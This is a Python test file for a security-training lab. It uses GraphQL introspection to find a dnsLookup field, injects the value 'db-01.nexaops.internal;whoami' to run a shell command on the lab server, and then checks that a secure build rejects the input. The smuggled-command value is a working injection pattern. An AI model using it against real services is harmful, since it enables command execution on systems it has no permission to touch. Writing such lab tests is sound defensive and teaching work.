"""Lab 31 graphql-dns-introspection, end to end through the NexaOps port (the gateway) with the operator's API key.

Finds dnsLookup by introspection, resolves a name normally, sends the walkthrough's name (which runs whoami and
solves the lab), then replays it against the secure build and leaves the lab reset in vulnerable mode.
"""
from __future__ import annotations

from conftest import secure_then_restore

LAB = "graphql-dns-introspection"
FIELDS = "{ __schema { queryType { fields { name args { name } } } } }"
LOOKUP = "query($n: String!) { dnsLookup(name: $n) { resolver answers } }"


def test_lab31_graphql_dns_introspection(api, academy):
    academy.fresh(LAB)
    schema = api.graphql(FIELDS)
    assert schema.status_code == 200, schema.text
    fields = {f["name"]: [a["name"] for a in f["args"]] for f in schema.json()["data"]["__schema"]["queryType"]["fields"]}
    assert fields["dnsLookup"] == ["name", "type"]
    assert api.graphql("{ me { username } }", auth=False).status_code == 401

    def lookup(name):
        response = api.graphql(LOOKUP, {"n": name})
        assert response.status_code == 200, response.text
        return response.json()

    ok = lookup("db-01.nexaops.internal")["data"]["dnsLookup"]
    assert any("Address" in line for line in ok["answers"]), ok
    exploit = lookup("db-01.nexaops.internal;whoami")["data"]["dnsLookup"]
    assert "svc-agent" in exploit["answers"], exploit
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = lookup("db-01.nexaops.internal;whoami")
        assert blocked["data"]["dnsLookup"] is None
        assert blocked["errors"][0]["message"] == "name must be a host name or IP address."

    def still_works():
        assert any("Address" in line for line in lookup("app-01.nexaops.internal")["data"]["dnsLookup"]["answers"])

    secure_then_restore(academy, LAB, replay, still_works=still_works)
